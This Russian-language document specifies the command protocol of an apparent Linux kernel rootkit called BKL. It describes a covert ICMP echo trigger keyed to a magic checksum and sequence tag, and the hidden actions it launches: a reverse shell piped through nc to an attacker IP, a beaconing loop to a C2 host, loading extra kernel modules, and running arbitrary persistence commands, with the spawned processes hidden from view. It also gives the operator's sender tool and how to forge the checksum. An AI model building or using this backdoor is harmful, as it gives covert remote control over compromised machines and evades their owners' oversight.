# Протокол ICMP-триггера (BKL)

## Триггер

IPv4 **ICMP Echo Request**, `type = 8`, `code = 0`, линейный skb (`data_len == 0`).

| Поле | Значение |
|---|---|
| `type` | `8` (ICMP_ECHO) |
| `code` | `0` |
| `sequence` | `0x14XX` — `0x14` метка, `XX` код действия (`ActionKind`) |
| `identifier` | подбирается отправителем так, чтобы ICMP checksum был равен `0x1929` |
| `payload` | `Data` действия |

Условия срабатывания в ядре (`src/trigger/icmp.rs`):
`type == 8 && code == 0 && checksum == 0x1929 && (seq & 0xff00) == 0x1400`.

## Action

Код действия — младший байт `sequence`: `seq = 0x1400 | action_code`.

| code | Action | Статус | Payload (Data) |
|---|---|---|---|
| `0x01` | `RevShell` | работает | `IPv4 (4 байта, network order) + port u16 BE (опц., 8081)` |
| `0x02` | `BeaconStart` | работает | `IPv4 (4) + port u16 BE (опц., 8081) + interval u16 BE сек (опц., 10)` |
| `0x03` | `UpdateLkm` | работает | путь к `.ko` (до 200 байт) -> `insmod <path>` |
| `0x04` | `Persistence` | работает | shell-команда (до 2048 байт) |
| `0x05` | `Test` | работает | произвольные данные -> лог `data_len` |

Все actions (кроме Test) запускают скрытый процесс через `call_usermodehelper`
(`GFP_ATOMIC`, `UMH_NO_WAIT`, `/bin/sh -c`); PID процесса скрывается через
`init`-колбэк (`on_init -> state::add(current pid)`), его дети — tracepoint
`sched_process_fork` -> `state::add(child pid)`.

- `RevShell`: `f=/tmp/.f$$; rm -f $f; mkfifo $f; sh -i <$f 2>&1 | nc <ip> <port> >$f`
- `BeaconStart`: цикл `while true; do echo bkl | nc -w 1 <ip> <port>; sleep <interval>; done`
- `UpdateLkm`: `insmod <path>`
- `Persistence`: `<command>`

## Отправка

Утилита `~/BKL/tools` (`cargo build`, бинарь `~/BKL/target/debug/tools`, нужен root/CAP_NET_RAW):

```
sudo ./target/debug/tools <dst_ip> <action> [arg]
  revshell [c2_ip[:port]]
  beacon   [c2_ip[:port]] [interval_sec]
  update   <path.ko>
  persist  <shell command>
  test     [hex payload]
```

`identifier` = `patch_word(fold(sum_words(ICMP-сообщение с identifier=0, checksum=0)), 0x1929)`:
итоговый `icmp_checksum(сообщение) == TARGET_ICMP_CHECKSUM == 0x1929`.
